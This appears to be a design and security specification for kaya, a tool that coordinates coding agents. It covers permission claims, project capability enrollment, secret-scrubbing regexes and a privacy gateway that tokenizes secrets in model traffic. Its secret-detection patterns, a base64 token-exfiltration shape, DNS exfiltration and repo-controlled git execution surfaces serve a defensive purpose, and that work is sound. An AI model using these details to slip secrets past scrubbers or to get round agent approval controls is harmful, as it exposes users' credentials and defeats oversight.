**Coordination events and project metadata (2026-11-02, Agent Coordination Phase 1)**: the AgentStateRegistry above remains a purely in-memory watcher projection and is never written to disk. The independent Coordination Engine persists Trigger / Decision / Disposition / Source cursors, transactional Outbox records and canonical-directory / observed-root project metadata in `~/.kaya/coordination/work.sqlite3`. It stores only stable event IDs, redacted references, source / timestamp / instance-generation facts and project paths — never guarded user text, terminal output, environment variables, API keys, tokens or custom authorization headers. Production Chat and watcher events create no pending execution Outbox and do not trigger a task-scheduling cutover; `scheduling_authority` remains `legacy`, and the existing ToDoList write path is unchanged. The database and WAL / SHM sidecars use 0o600 with a 0o700 directory, are write-denied at the control plane, denied to IM sensitive reads (and remote nodes expose no generic file-read surface) and excluded from diagnostic exports; app_log records only fixed error codes and counters. A project canonical_root or observed_root is local path metadata: Phase 1 does not scan project content, AGENTS.md, skills or MCP and does not widen the trusted root.

**Reliable work and controlled coordination (2026-11-03, Phases 3–5)**: the same database adds Mandates, WorkItems, Assignments, reservations and execution Claims, fixed effect receipts, acceptance / artifact metadata, immutable plans and dependency bindings, proactive rules, stall / Watchdog receipts and external Source references. It stores only typed whitelisted scalars, redacted summaries, identities, timestamps, hashes and references — never request bodies, code, terminal output, environment values, authorization headers, model prompts / responses or credentials. Summaries and LLM views are Strict-scrubbed and receipts are bounded. Task authority remains legacy until an explicit local-user migration; both writers stop while migrating. After cutover, the old localStorage snapshot is audit-only; rollback requires stopped writers, ambiguous-delivery reconciliation and a reverse checkpoint. Old failReason / verdictSummary text does not become proof of termination or acceptance. Only the local user can approve plans or adopt work; LLM, remote nodes, Bot and external PR / CI events cannot forge approval. Dependencies exchange approved acceptance / artifact references, not another project's content. Observe is the default and does not execute. Auto requires a written rule, current Policy, project and execution authorization, and read-only or verified isolation boundaries. Missing task semantics remain observation-only. Stall records contain no screen content. The standalone LLM Watchdog has been retired (no new reservations or model calls; legacy policy fields and diagnostic receipts remain readable and startup cancels legacy pending receipts, see §8.5). The Coordination Engine runs strictly locally (no cross-device peer work views or cross-device dispatch); external imports add scoped context only. Upgrade recovery (`WorkStore::recover()`) never fabricates termination or release for unknown historical cross-device executions: `unknown` receipts and non-zero active child counts remain intact, `held` Claims without authoritative zero-delivery proof or complete termination proof stay `held` with `execution_state = unknown`, and affected open local work items converge to `waiting_on = person` for manual verification (never stranded waiting on `worker` or `delivery`). Existing file permissions, IM sensitive-read / control-write denial and diagnostic exclusions apply.

Continuous descendant / native task termination evidence is not yet available. Process-group exit cannot prove that escaped background work has ended; Claims for ordinary tasks that have actually been delivered remain held on every platform. Idle, main-PID exit and group disappearance do not create release or acceptance evidence.

The final database permission for each actual key uses one write-lock snapshot. After releasing that transaction, only a non-serializable in-memory receipt remains, bound to the exact working directory used for the decision; the final registry check must still match it. The execution device then samples the real original process identity again and checks the original write domain, current frame, safety observations and receipt generation without waiting for locks. Concurrent permission commits, process changes, unconsumed observations or captures in flight reject the write. Passing permission checks does not establish an input attempt. Only the actual writer, after nonblocking retirement of the old menu ticket, activates the input proof immediately before the OS call; predicted echo cannot become owned input before that attempt. All WorkStore connections invalidate old receipts through the shared atomic generation in `<db>.gate-epoch`, including application processes using the same control directory. This fixed-inode file contains only a format header and counter, uses 0o600 permissions, and follows the control directory's read/write denial and diagnostic-export exclusions. It must not be deleted, replaced or reset during use. Cross-device admission config `remote/peers.json` independently uses an `fs2` cross-process file lock (`peers.lock`) + `O_NOFOLLOW` + `fchmod(0o600)` atomic rename (see §4.9) and does not use `peers.json.gate-epoch`. It stores no screen content, input, permission bodies or credentials and provides no cross-device atomic transaction. An exited empty history with no pending facts or in-flight captures does not block other sessions.

Local coordination dispatch reads all projects, roots, grants and capability snapshots in one authoritative `BEGIN IMMEDIATE` SQL snapshot and binds its database receipt. Live caches are used only for previews, not actual write authorization. A change to grant contents revokes the old capability snapshot in the same SQL transaction; until scanning finishes, a new grant cannot authorize a new permit using the old Ready snapshot. An identical grant preserves the snapshot. The in-memory `ExecutionCapabilityPermit` also binds the original strong instance identity, cwd, complete coordination facts, earliest fact/snapshot expiry, local publication version and model-library source ticket. Issuance uses a fixed copy made under the registry lock. The final check compares live facts and cwd under a registry try-lock, only try-reads the local publication ticket, and atomically checks database and model-source tickets. It does not repeat filesystem, actor or read-model work. The local publication barrier still covers the entire interval from SQL submission through cache update. Cancellation, panic or an uncertain result stops issuance: ending a Future does not prove its queued SQL never committed. Certificates never enter the database, IPC, diagnostic exports or model requests and do not freeze the external filesystem.

The model-capability catalog is read from the real `.kaya/model-library.json` under the engine's configured HOME. A shared in-process Source lock and fixed-inode control lock cover the read, parsing, pure capability projection and source-ticket issuance. There is no mtime or stale engine-cache fallback. A missing library is a valid empty library under the existing load semantics; other read, format, control-header or lock errors reject issuance. `model-library.json.gate-epoch` contains only a format header and atomic counter, uses 0o600 permissions, and must not be deleted, atomically replaced or reset during use. Every main-library save goes through `write_store`, holding that same control lock and invalidating old tickets before and after the entire `write_with_backup` operation: the first write, backup, temporary file, sync and rename, including success, errors and unwinding. The full read-modify-write `STORE_LOCK` remains process-local; this does not introduce a cross-process RMW transaction. Rust and TS control-write denial, IM sensitive-read denial (and remote nodes expose no generic file-read surface) and diagnostic-export exclusions cover the library and clock family, dot-suffix variants and globs that can match them. Catalog snapshots and source tickets are not serialized, and their Debug output omits contents. This adds no persistence of model requests, terminal content or credentials.

Formal dispatch re-verifies native identity and fresh Idle facts at write checkpoints. Exact input-echo proof between body and submit is short-lived memory bound to this effect, Claim, body hash and original write domain; screen content is never persisted. The first actual write retains its original domain for termination reconciliation and local user completion. Completion holds the original Claim domain lease through transaction commit; replacing or removing a PTY cannot bypass outstanding original IO. A Claim can be released only with complete termination proof for the original task and all descendants (or authoritative zero-delivery proof before delivery), quiet original IO and zero child executions; main-PID or process-group disappearance alone does not satisfy this proof, and exit never creates acceptance or revives stopped work. Plan Context subscriptions come from the durable original user Trigger, not caller-supplied conversation IDs.

Legacy perception and reflection use short references for structured task parameters. The host-only queue_item_ids metadata vector resolves them within the Rust tool for this turn, restricted to existing snapshot members. This mapping is not authorization and is not persisted. PII and secret scrubbing of summaries, evidence and ordinary input remains unchanged.

**Project capability enrollment (2026-11-02, Agent Coordination Phase 2)**: project content is scanned only after the local user explicitly opens "Project capabilities" on a running agent card and confirms the granted scope. LLM tools, IM and remote nodes cannot call the enrollment command or widen a granted root. The scope is the project root resolved from the instance cwd (re-verified by the backend; the frontend never supplies a path), plus any standard agent user-config roots the user ticks and any extra directories outside the project the user enters manually. Every root is canonicalized, symlinks and non-directories are rejected, and reads go through directory-handle `beneath` whitelisted relative paths. The scanner never executes project scripts, hooks, MCP commands, agent CLIs or Git subprocesses. Enrollment and scanning anchor the original no-follow object before canonicalization (dev/ino on Unix; volume serial and file index from the original Windows `OPEN_REPARSE_POINT` handle, rejecting all reparse points). The canonicalized object and every later reopened handle must match that anchor; replacing either a file or directory is rejected. Enrollment, refresh and revocation share a per-(project, agent) lock, and scanning re-reads the durable grant before proceeding. Revocation cannot publish a stale snapshot. Files are opened nonblocking within the same scope constraints and verified as regular files by handle; FIFOs and other special files are rejected without blocking scans or revocation. Directory enumeration attempts are capped at 256 before filtering and sorting.

Persisted capability snapshots contain only: capability name / kind / scope / enabled and automatic-vs-manual invocation semantics; read / write / execute / network restrictions derived from known tool names; known model-capability requirements; relative paths inside granted roots, content SHA-256 and observation time; and whitelisted model / thinking / permission scalars with their sources. They **never** contain rule, skill or subagent bodies, descriptions / when-to-use, MCP command / args / URL / env / headers, provider config, API keys, tokens, secrets, custom authorization headers or any generic config-file copy. Every name, source and config scalar exposed to the LLM is Strict-scrubbed both when built and again at the view boundary. Snapshots are stored per project and agent; revoking removes only that `(project, agent)` grant and snapshot, and the project drops back to `metadata_only` when its last grant is revoked. A failed refresh keeps the previous snapshot but marks it degraded, and effective capabilities become unknown. None of these facts or snapshots advances `work_revision`, sets the task-scheduling tombstone, or changes legacy task write authority.

Follow-up instructions sent after the local user explicitly selects a work item first pass through Strict guard and bind to the original work, project, action and resource scope. Message bodies enter only a bounded in-memory vault (up to 32KiB per item, 32 items, 512KiB total, 15-minute TTL); the coordination database stores only a random reference, content hash and execution identity, never instruction text. On app restart or when a body expires or is missing, the engine never falls back to sending the original task goal. Ordinary chat, Context subscriptions and bots never dispatch automatically because of linked work. Local follow-up instructions verify full identity per attempt; timeouts and possibly-written outcomes never trigger automatic resend. Delivery status is stored and displayed separately from the underlying work status, and follow-up input never produces task completion proof. Resuming already-released work acquires an exact target only from the original strong instance or original approved plan, creating a new reservation bound to the new instruction in the same Source transaction while preserving prior acceptance records; missing original instance, generation change or unsettled prior execution never forwards to another process on the same pane.

**Methodology injection (methodology.md, 2026-09-25)**: `~/.kaya/methodology.md`
is a coding-methodology file you place inside the trusted root yourself; when
the commander role section's injection condition is met (terminal_write and
agent_state both in the tool table), its content is sent verbatim to your
selected model as part of the system prompt. **Note: the injection does not
pass through output scrub** (unlike the trusted-read `cat` path — content read
via `cat` still goes through gate-4 redaction, while the system-prompt
injection is verbatim); make sure the file contains no sensitive information
before writing it. The file already lives inside the trusted root, so the
injection does not widen the LLM's visible surface. Content beyond 640 bytes
is truncated on a UTF-8 character boundary (so a large file cannot crowd out
the system-prompt budget). When the file is missing or empty, a built-in
default methodology (zh/en) is injected instead — that default has nothing to
do with the user file.

### 7.8 v3.0.7 Scrub Hardening Batch (2026-10-08, four-track audit fixes, both mirrors synchronized)

- **Unterminated-PEM fallback (P1)**: run_shell's 100KB cap and
  terminal_read's window truncation both happen **before** scrub; when the
  cut lands inside a PEM block the END marker is lost, the whole-block regex
  misses, and base64 fragments (<20 chars) leak out. `scrub_text` gains
  truncated-PEM detection: an unpaired `-----BEGIN … PRIVATE KEY-----` is
  redacted from its position to the end of the text, and an unpaired END
  redacts from the head of the text to that END, under the category
  `private-key-truncated`, running at Tier 0 immediately after the
  whole-block match — uniformly effective for every caller (run_shell /
  terminal_read / agent_report / the user-input guard). The truncation order
  cannot be inverted (truncating after scrub would cut a placeholder in half,
  and the output cap is a hard constraint), so the fallback lives inside
  scrub.
- **Entropy charset gains `_` and `-` (P2)**: the previous
  `[A-Za-z0-9+=]{20,}` shredded underscore/hyphen-segmented tokens such as
  `rk_live_…` / `whsec_…` / `AGE-SECRET-KEY-1…` / Cloudflare tokens into
  pieces that slipped through. The widened charset comes with three guards: a
  hit containing `-` / `_` requires three-class character diversity plus at
  least one digit, and canonical UUIDs are explicitly allowed through; `/` is
  still excluded (the macOS path false-positive precedent). The same batch
  adds 8 Tier 0 patterns against gitleaks: `rk_live_` / `rk_test_`
  (rollbar-token), `whsec_` (slack-signing-secret), `AGE-SECRET-KEY-1`
  (age-secret-key), `dckr_pat_` (docker-pat), `ntn_` (notion-token), `sbp_`
  (supabase-token), `lin_api_` (linear-api-key), and Slack webhook URLs
  (slack-webhook-url). The `[REDACTED:…]` placeholder has a boundary guard,
  so the widened entropy pattern cannot swallow it a second time. **Known
  trade-off (residual false-positive surface)**: user-typed all-caps +
  digits + hyphen identifiers (build numbers, ticket IDs such as
  `E2E-SCHEDULED-PROMPT`) pass the three-class-plus-digit guard and get
  redacted as secrets by the user-input guard — privacy-first and accepted;
  the e2e fixture (`tests/e2e/schedules.spec.ts`) was already adjusted for
  exactly this shape.
- **AWS_KEY_RE alignment (P3)**: unified on both sides — quote tolerance
  after the key name (the `"aws_secret_access_key": "…"` JSON form) + a bare
  `AKIA[0-9A-Z]{16}` branch + quote tolerance around the value. A bare
  40-character secret access key (no prefix, contains `/`) is deliberately
  NOT matched context-free (too large a false-positive surface); the fallback
  is key-name anchoring (this item + env-var-secret + `scrub_env_value`).
- **Bearer relaxation (P4)**: Rust originally required the token to contain
  1–2 `.` (only the JWT shape), so opaque bearer tokens (OAuth gateway tokens
  etc.) leaked; both sides are now unified to no dot requirement + a minimum
  body length of 8 characters (natural language like "Bearer bonds" is not
  swallowed). 2026-10-09 round-2 addition: the TS side's case caliber was
  aligned with Rust's `(?i)` (`BEARER` / `AUTHORIZATION` match in any case;
  the `eyJ` JWT branch stays case-sensitive).
- **Env-snapshot scrub carries the KEY name (P5)**: the boot environment
  snapshot previously scrubbed value by value, so name-anchored patterns
  (AWS_KEY_RE / env-var-secret) were unreachable and a 40-character
  `AWS_SECRET_ACCESS_KEY` value would be injected verbatim into the
  subprocess env. The new public helper
  `kaya_core::llm::scrub::scrub_env_value(key, value)` (shared by desktop +
  CLI) Strict-scrubs the whole `key=value` string and then strips the prefix
  to recover the value; if the key name itself falls inside the redaction
  span, the entire placeholder is taken as the value (fail-closed).
- **URL-credential caliber unified (P6)**: PASSWORD_IN_URL_RE's protocol list
  gains `ftp|ssh|git|clickhouse|nats|kafka|ldap`; the TS url-credentials
  entry is widened from http(s)-only to Rust's arbitrary-scheme `user:pass@`
  caliber (the leftmost-match semantics are verbatim-identical on both sides,
  and the registry order is synchronized to prevent category drift).
- **API_KEY_RE quote after the key name (P3-remainder)**: in the
  `{"api_key": "…"}` form, the `"` between the key and the colon previously
  broke the match (short values without an `sk-` prefix would leak); both
  sides add `['"]?`.
- **Watcher excerpts / status summaries are always Strict (P7)**: all exits
  of the interaction watcher and the remote path (interaction_answer /
  agent_status) previously followed the user's scrub level — passively
  captured screen content should not degrade with the user's chosen level;
  they now run at `Strict` unconditionally, the same caliber as
  `llm_decide`'s screen summaries.
- **list_dir output passes scrub (F2)**: directory-listing filenames
  previously bypassed scrub (a filename like `backup-sk-….txt` would carry a
  secret shape into the context); the output now uniformly passes the shared
  scrub level (the same level as run_shell / terminal_read — Tier 0 fires at
  every level) with `hadRedactions` in the metadata, and ordinary filenames
  are unaffected.

### 7.9 The encoded-secret Decode-and-Rescan Layer (2026-10-08, single-layer base64/hex)

**Motivation**: §12 previously admitted "base64-encoded secrets cannot be
caught" — the scrubber is regex-based, so a payload shaped like
`echo "$TOKEN" | base64` matches no Tier-0 pattern; and the high-entropy
fallback deliberately excludes `/` from its character class (the macOS path
false-positive precedent), so even entropy misses standard base64 strings
that contain `/`. Content that bypasses scrub into the context could then
be exfiltrated via DNS subdomain encoding (see the CVE-2025-55284 entry in
§5.1). gitleaks v8.26+ solved the same class of problem with
"decoder: base64/hex, decode then recursively rescan" — this section is its
**bounded** port.

**Semantics**: for base64/hex-shaped candidate spans in the text, decode
and rescan the decoded bytes with the **Tier-0 concrete secret pattern
set** (provider tokens / API_KEY_RE / AWS_KEY_RE / bearer / JWT / PEM BEGIN
markers / password-in-url / DB URLs — the existing static regexes; the Rust
side literally reuses `tier0_core`, so the two pattern tables cannot
drift). **Only when the decoded content hits a concrete pattern** is the
original encoded span replaced wholesale with `[REDACTED:encoded-secret]`.
No hit on decode → the original text is preserved (bare sha256 hex, random
base64, PEM public-key bodies are all untouched — **zero false positives
by construction**).

**Boundaries and guardrails (Rust `scrub.rs::scrub_encoded_secrets` ↔ TS
`scrubber.ts`'s encodedSecretB64 / encodedSecretHex entries, verbatim
parity)**:

- base64 candidates `[A-Za-z0-9+/\-_]{24,}={0,2}`, total length ≤ 4096;
  spans containing `-`/`_` are decoded as base64url (mixed forms containing
  both `-`/`_` and `+`/`/` are skipped on both sides by the same rule);
- the length must be a multiple of 4 (canonical padding) before decoding is
  attempted — Rust's engines default to RequireCanonical while TS `atob`
  is lenient about missing padding, so without the explicit check the two
  sides would drift;
- hex candidates `[0-9a-fA-F]{40,}` (ASCII `\w` boundary = JS `\b`), even
  length, ≤ 4096 chars, decoded byte-pair-wise then lossy UTF-8
  (`from_utf8_lossy` ↔ `TextDecoder`'s default U+FFFD replacement,
  equivalent);
- **depth 1**: decoded content only passes the Tier-0 pattern set (not this
  layer, not entropy) and is never decoded again — multi-layer nested
  encoding remains a known limitation (§12);
- candidates inside PEM blocks, and candidates flanked exactly by a
  `[REDACTED:...]` placeholder boundary, are skipped (reusing the entropy
  layer's guard);
- only candidate spans are decoded — never the whole text — so the cost is
  bounded (scrub runs on every ≤100KB tool output);
- **known divergence (2026-10-09 review)**: Rust's `general_purpose`
  engines also reject non-canonical base64 trailing bits (the span is left
  untouched), while TS `atob` does not validate them — an adversarially
  crafted non-canonical span can therefore decode (and redact) on the TS
  side but not on the Rust side. Only triggerable by deliberately
  constructed input; canonical encoder output is always canonical and never
  hits this divergence.

**Call position (parity hard constraint)**: after the tier dispatch and
**before** the high-entropy fallback (the existing philosophy that concrete
patterns win the category; most spans entropy could catch are still caught
by it first — this layer covers what entropy's character class / diversity
guards miss). It runs at every level (Minimal/Balanced/Strict) — it is
Tier-0 semantics. Tests: 9 Rust fixtures (`encoded_secret_*`) mirrored
one-by-one in TS — standard base64 with `/`, base64url, and hex GitHub PAT
hits; bare sha256 / random base64 / PEM public-key body untouched; double
encoding not recursive; >4096 spans skipped; no swallowing of adjacent or
overlapping placeholders.

### 7.10 Task-Queue Perception: Git-Digest Collection and the evidence Field (2026-10-10)

- **The git digest is collected by kaya itself, not initiated by the LLM**: before
  a perceive / report turn, the Rust `task_repo_digest` command directly spawns
  read-only git subcommands via `std::process` (`rev-parse` / `symbolic-ref` /
  `status --short` / `diff --stat HEAD` / `log --oneline -8`), **bypassing
  run_shell / the policy gate**; no stdin, `--no-optional-locks` disables index
  writes. All known repo-controlled execution surfaces are closed (verified
  2026-10-10 round 6/7): `-c core.pager=cat` disables the pager,
  `-c core.fsmonitor=false` disables any repo-configured fsmonitor hook,
  `-c log.showSignature=false` disables signature verification (the repo's
  `gpg.program`), and attribute filters (`filter.<driver>.clean`) are fully
  neutralized on git ≥ 2.40 via `GIT_ATTR_SOURCE` = the empty tree — on older
  git a theoretical surface remains: a repo-committed `.gitattributes` pointing
  at a filter driver runs on re-hash (its prerequisite is that the local
  `.git/config` has already been written with the driver command — the same
  order of compromise as a malicious checkout that can already execute code).
  The process environment's `GIT_DIR` / `GIT_WORK_TREE` / `GIT_COMMON_DIR` /
  `GIT_INDEX_FILE` / `GIT_OBJECT_DIRECTORY` /
  `GIT_ALTERNATE_OBJECT_DIRECTORIES` / `GIT_CONFIG_COUNT` /
  `GIT_CONFIG_PARAMETERS` / `GIT_CONFIG_GLOBAL` / `GIT_CONFIG_SYSTEM` /
  `GIT_EXEC_PATH` are stripped (11 variables — preventing repo redirection /
  config injection / subcommand-resolution redirection); 5-second timeout +
  kill_on_drop.
  **The LLM's run_shell does not open up git** (its execution surface includes
  `-c alias.x=!cmd` / `--exec-path` and more; a subcommand allowlist is a separate
  v2 effort).
- The concatenated output is first truncated to 4 KB (char-boundary back-off),
  passed through **Strict output scrub**, and then re-checked against the 4 KB
  truncation (placeholder replacements can expand back over the limit,
  2026-10-10 round 5) before entering the prompt; the cwd
  comes from OSC 7 tracking (the same source as terminal_read). The audit trail
  only records "which pane was sampled and how many bytes were produced" (app_log
  tag `repo_digest`) — never the content.
- `task_queue report` gains an optional `evidence` field (≤500 characters,
  fail-closed validation on the frontend): its content is the LLM's **reference
  summary** of already-scrubbed evidence (e.g. "2 new commits in git log") and
  never carries the evidence itself; it is persisted with done/failed entries in
  the localStorage persist store (at the same level as other task fields, never
  entering the ~/.kaya audit flow).
- The report turn's agent self-report (terminal_write) still goes through the
  existing grant card (controlGrants) — the authorization surface is unchanged;
  with coding mode off it degrades to a read-only summary.

### 7.11 Gateway Reversible Tokenization (2026-10-13, Model Gateway Phase 1)

**Position: a second privacy pipeline running parallel to the 5 gates.** The
5 gates protect kaya Chat's own LLM traffic; the driven coding agents
(claude-code / kimi-code / opencode / codex) previously connected **directly
to their providers** — entire repo file contents, diffs, and terminal output
went straight to the model with no kaya inspection capability (a structural
gap: if you're not on the traffic path, inspection is impossible). The model
gateway puts the redaction layer on the traffic path: once attached (since
2026-10-14 convergence is predicated on the per-agent toggle — see "Attach
and detach" near the end of this section), an agent's config is converged to
the gateway form (base_url always points at `http://127.0.0.1:<port>`, still written through the existing
apply_config/sync machinery), and all of the agent's API requests are
forwarded through the loopback gateway after passing a **reversible
tokenization** pipeline. It is not a "6th gate" (policy / safety / execute
isolation don't apply to pure forwarding); its detection rules share the same
source as Chat scrub (the `gateway_rules()` export in kaya-core `scrub.rs`,
so rule evolution follows the existing "Rust table + TS mirror in the same
PR" discipline).

Desktop Chat runs through the local Codex App Server and the selected model gateway route. Requests stop if the gateway is unavailable. Local interactive turns can read and edit ordinary files in `~/.kaya/` and projects explicitly authorized for Codex, including settings, history, memories and Git data. The system sandbox blocks network access for workspace commands. Read-only supervision, temporary handoffs and remote tasks do not receive these permissions. The host manages credentials. Personal terminal data in `~/.codex/` remains separate.

**The three pipeline stages** (spec §3/§5/§6):

1. **Outbound**: the before_request hook runs the detection rules over the
   request body's text fields (messages content / tool descriptions etc.,
   field by field per protocol schema); hits are replaced with
   **shape-preserving tokens** (`sk-…` forms only swap the character run,
   emails keep their domain structure, phone numbers keep their length and
   prefix run, JWTs stay decodable; since 2026-10-22 Chinese ID card and
   credit card numbers are shape-preserving too instead of opaque
   `kaytok_…` tokens — ID tokens are same-length digit runs with a valid
   GB11643 check digit, card tokens keep separator positions with a valid
   Luhn check digit, so the model sees an ordinary-looking ID / card
   number and cannot tell anything was touched). The same hook rewrites the
   `kaya/<slug>` model alias (slugs are frozen immutable; since the
   2026-10-16 provider-hierarchy refactor the slug is **model-scoped**
   (derived from the model id), falling back to `kaya/<legacy_entry_id>` →
   `kaya/<provider_id>` when absent — the gateway resolves both legacy
   forms permanently, and all forms route identically) back to
   the real model and swaps the placeholder token for the real key (see
   below).
2. **Mapping**: token = f(HMAC(secret, per-machine random key), target
   shape). With the same local key and token format, the same content
   yields the same token across requests, sessions, and app restarts. Prompt
   prefix caches can reuse the rewritten prefix after the first request,
   and one entity (e.g. the novel
   character "Zhang Wei") maps to the same pseudonym in every session, so
   the model sees consistent text. The per-machine key lives at
   `~/.kaya/gateway/token.key` (0o600, randomly generated on first launch;
   rotation = all tokens invalidated, one collective cache miss).
3. **Inbound**: the after_response hook restores tokens within JSON/SSE
   carriers. JSON strings are decoded first; Chat `function.arguments`,
   Responses `arguments` and Anthropic `partial_json` use a separate inner
   JSON encoding layer before the outer response is serialized again.
   Quotes, backslashes and newlines retain their real values. SSE parameter
   windows are isolated by response/call/index and handle tokens split
   across network chunks or parameter-delta events. Responses custom-tool
   input/delta uses a separate plain-text window, without inner JSON escaping.
   The agent receives real values in tool arguments (write_file contents etc.)
   and assistant text. **The model only ever sees tokens**; gateway logs and
   audit only ever see tokens and counts.

**Developer-role contract for Responses→Chat (2026-11-26)**: the default is
`Preserve`, leaving `developer` unchanged for official OpenAI and unknown
upstreams. DeepSeek and Kimi Coding, which was observed rejecting that role,
use `System`; Kimi matches only exact HTTPS `api.kimi.com` on default port 443
with no userinfo. Generic and Codex conversion share this policy without
changing message order, user content, media, tools or refusals. HTTP,
non-standard ports, lookalike hosts and unknown upstreams never trigger a role
guess, and an upstream 400 never causes a hidden role rewrite or cross-protocol
retry. Kimi's `system` role still uses array content. That specific
`system + array content` shape currently has only mock evidence and has not been
validated against the real Kimi service; role and ordering regressions are not
proof of live compatibility.

**Codex `apply_patch` tool bridge (2026-11-21, Responses→Chat)**: only a
verified Codex token enables it. Requests without a token or with an unknown
token always use generic conversion, with no apply_patch bridge, namespace
flattening, global-takeover raw model names or Codex reasoning replay. The
adapter rewrites the inbound `custom apply_patch` declaration into exactly
one Chat function (whose argument is the complete raw patch text) and
strictly unwraps the upstream call back into a `custom_tool_call`. The
bridge is a **pure shape conversion**: it runs **after** outbound
scrubbing/tokenization and **before** inbound restoration — tokenized
patch content is restored verbatim through the existing Responses
custom-tool plain-text window; `tool_search` / `web_search` declarations
are omitted (the adaptation path provides no search). **The gateway
executes no tool** and makes no client-side authorization decisions;
executability remains the client's call. A mismatched argument shape or a
missing explicit `tool_calls` terminal only produces an error frame, never
a half-delivered item.

**Codex namespace flattening (2026-11-25, Responses→Chat)**: only the
Codex-specific conversion flattens legal embedded `function` members of
`type=="namespace"` tool groups into deterministic request-scoped Chat
aliases: `<sanitized name first 27 bytes>_kns_<first 16 bytes of
sha256(length-prefixed namespace, name)>` (at most 64 bytes, two-way
mapping). A namespace group's `name` must be a string: missing / `null` /
non-string rejects the whole request even when `tools` is empty;
`multi_agent_v1` is omitted as a whole group before the `tools` array is
checked, while other valid group names without a `tools` array are
rejected. `required` is still rejected after omitting any optional
declaration. `""` and `functions` are default groups whose members keep
their original names and take part in the alias-conflict gate; an alias
that maps to a different identity or collides with a default function name
rejects the whole request. The `namespace` value on history
`function_call` / `function_call_output` and explicit `tool_choice` is
treated as default only when absent / `null` / `""` / `functions`; other
strings are explicit namespaces. The original namespace text never goes
upstream: declarations, history and explicit choices are all rewritten to
the same alias. Historical references do not activate the return path: only
aliases actually declared in this request's `tools` are restored to
`(namespace, name)`; historical-only aliases fail as `Upstream` and never
produce an executable item. An explicit non-default `tool_choice` target
must be declared in this request; whole-group namespace selections,
`multi_agent_v1` named selections, nested `custom` / search or other
non-function members, non-string namespaces and undeclared targets are
rejected before forwarding. The `apply_patch` bridge, failure terminal
rules and `tool_search` / `web_search` omission boundaries are unchanged.
Generic (non-Codex) conversion still rejects namespace in tool
declarations; generic history items follow the existing unrecognized-item
rule and gain no new rejection. The alias is a stable naming device, not a
security credential or anonymization guarantee: it is derived
deterministically from the original namespace/name, so the original
namespace can be guessed and verified; do not describe this hash as privacy
protection.

**Key properties and invariants**:

- **Only semantics-preserving rewrites may run automatically**: response
  restoration repairs the agent-side text, but it cannot undo the semantic
  impact the upstream model has already received. False positives are not
  harmless self-healing events. Actions are decided by **field context ×
  match confidence × scrub level**: PatternPii and Heuristic matches in
  technical fields are observed but not rewritten, while named secrets are
  still tokenized. Restoration is a compatibility fallback, not a reason to
  loosen detection. Chat's irreversible `[REDACTED:category]` semantics stay
  untouched: one-shot egress and sustained round-trips have different optima.
- **Single-line token alphabet `[A-Za-z0-9._@-]`** (spec §16-E4): a
  multi-line token cannot survive JSON string `\n` escaping byte-for-byte,
  so automatic PEM tokens keep the BEGIN and END markers on one line. A
  single final `.` prevents the end of one PEM token from overlapping the
  start of another. The scalar restorer still matches bytes, while the JSON/SSE carrier layer
  distinguishes text, tool parameters and opaque protocol fields. Protocol
  ID/name/signature/encrypted-content values are retained in their declared
  locations. SSE event, id, retry and comment fields are preserved verbatim.
- **Response protocol context**: structural enums such as roles, stop reasons
  and statuses are retained according to their Chat choice/message, Anthropic
  message/block/delta or Responses response/item/event positions. Same-named
  fields in tool business payloads are restored normally; field names do not
  grant a global exemption. Anthropic thinking text and signatures, including
  start/delta carriers, and `redacted_thinking.data` remain unchanged so complete
  blocks can be passed back during tool use. Chat response `message.audio` and
  `delta.audio` preserve `id` and `data`, while audio transcripts still restore.
  Opaque handling covers only string or null values in known carriers.
  Malformed objects and extra fields still undergo restoration.
- **Schema and compaction**: Chat, Responses and Anthropic tool-parameter and
  structured-output schemas are traversed through properties, definitions,
  combinators and array subschemas. `required` names and local references such
  as `$ref` that can be resolved within the same schema are scanned as protocol
  metadata, including for named secrets. Local URI fragments are strictly
  percent-decoded before resolving a valid JSON Pointer. Undeclared names and external or
  unresolved references retain their prior scanning rules. Responses also uses
  that structural classification during restoration. Business values such as
  enum, const, default, examples and description, and same-named fields in
  ordinary tool payloads, are processed as usual. Native Responses compaction
  items preserve string/null `encrypted_content`, `id` and `created_by` in both
  directions; malformed objects, extra fields and same-named business fields
  are still scanned. This covers the existing native `/responses/compact` to
  `/responses` round-trip and does not expand ChatGPT's exact-path gate or any
  adapter endpoint allowlist.
- Valid function descriptions and parameter schemas inside Responses namespaces
  use the top-level tool payload privacy policy. Malformed groups or members
  use unknown-field handling. Named secrets remain subject to their normal rules.
- **Bounded SSE restore state**: streamed content, refusal, plaintext reasoning
  and audio transcripts have separate windows by protocol, item and content block. Token
  boundaries are evaluated across events. Terminal snapshots are restored
  independently. An unfinished event is limited to 1 MiB. Pending event payloads
  and text and parameter windows share 1 MiB, with at most 1024 pending
  events and 256 active streams. A terminal event first finishes its windows and
  releases earlier events that are ready, then applies the pending budget to work
  that still needs to wait. Each ready event is forwarded in order within the
  1 MiB encoded event limit.
  A byte that does not occur in any restore token rules out
  incomplete prefixes that cross it. Full matches and boundary checks still run.
  Complete candidates and strict prefixes share a sparse trie with build limits
  of 262,145 unique states and 16,777,216 probes. Dictionary links enumerate
  suffix matches and each terminal node stores one token identity. Dense suffix
  chains use an incremental left-boundary limit to skip candidates that
  begin too late. Large
  inputs emit ready prefixes in 16 KiB batches. Above the trie budget,
  complete candidates and strict prefixes can use shared KMP for one token or up to eight tokens totaling
  16 MiB, or a mixed index combining the short-token trie (at most 256 bytes
  each and 256 KiB total) with an index for longer tokens. Longer tokens may
  share up to eight KMP prefix groups, each followed by branches of up to
  32 bytes. The groups share a 64 MiB failure-table budget, and construction
  limits input bytes, comparisons and branch storage. Without a full index,
  groups keyed by a 256-byte prefix track their shared prefixes after a full
  prefix is observed. Compressed failure tables share a 64 MiB budget and
  are built one block at a time as matching depth grows. Published blocks are
  immutable and shared by responses using the matcher. A stream that cannot
  acquire a cold block's build lock uses the exact fallback. Active state and
  work are bounded per stream, and exceeding those limits
  rebuilds the fallback from the current unsent window. For each eligible
  completed group prefix, new bytes narrow the exact range of aliases that
  can still extend it. A mismatch releases that branch immediately. Prefix
  states and short tokens determine which bytes can be sent. The fallback looks for fixed-length prefixes newly completed by the
  fragment, including up to 255 unsent bytes from the previous fragment. A
  deadline based on the maximum token length for each matching prefix allows
  long-prefix checks to be skipped when no such candidate can still extend.
  Other cases use bounded comparison and reuse verified prefixes. Complete candidates
  use last byte, length, rolling fingerprint and left-boundary filters before
  exact byte comparison. Verified candidates can await their right boundary.
  Restore, terminal and usage observation, and protocol adapters accept CR,
  LF and CRLF as line endings. Split CRLF counts as one line ending. A CR
  blank line is dispatched promptly and each protocol retains its EOF rules.
